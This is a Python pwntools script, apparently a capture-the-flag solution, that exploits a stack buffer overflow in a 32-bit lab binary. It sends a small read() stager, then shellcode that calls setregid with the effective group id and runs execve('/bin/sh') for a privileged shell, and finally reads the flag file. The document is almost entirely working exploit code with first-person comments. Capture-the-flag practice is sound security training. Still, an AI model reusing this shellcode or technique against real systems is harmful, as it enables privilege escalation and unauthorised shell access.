from pwn import *
import os, re

elf = ELF('./stack-ovfl-no-envp-no-argv-32')
context.arch = 'i386'

# I created a Stage 1 stager because the initial buffer is too small to
#   hold the full shellcode. This stage calls read() (syscall 3) from
#   stdin (EBX=0) to read more bytes directly into the stack at an
#   offset from ESP. Then, it jumps (jmp *%ecx) into that new data.

stage1 = asm('''
    .att_syntax
    
    xor %ebx, %ebx
    lea 0x30(%esp), %ecx
    mov $100, %dl
    mov $3, %al
    int $0x80
    jmp *%ecx
''')

# I defined Stage 2 as my actual payload. This is the code that gets
#   read in by Stage 1. It performs the getegid, setregid, and
#   execve calls to finally give me the privileged shell.

stage2 = asm('''
    .att_syntax
    
    push $50
    pop %eax
    int $0x80
   
    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80
    
    push $0x0068732f
    push $0x6e69622f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    xor %edx, %edx
    push $11
    pop %eax
    int $0x80
''')

# I ran the program once to find the buffer address using a core dump,
#   allowing me to know exactly where to point my first jump.

io = elf.process(env={})
io.send(b'A'*16 + b'BBBB')
io.wait()
core = io.corefile
buf_addr = core.stack.find(b'A'*16)
os.unlink(core.path)

# I restarted the process and sent my first payload. This contains Stage 1
#   padded to 16 bytes, followed by the address of the buffer to overwrite
#   the return address.

io = elf.process(env={})
payload1 = stage1.ljust(16, b'\x90') + p32(buf_addr)
io.sendafter(b'name: \n', payload1)

# Now that Stage 1 is running and waiting for input, I added a short
#   sleep to allow the process to read the read() syscall, then I sent
#   Stage 2 preceded by a small NOP sled. Stage 1 reads this in, and then
#   immediately jumps into it to execute the shell

sleep(0.1)
io.send(b'\x90' * 20 + stage2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
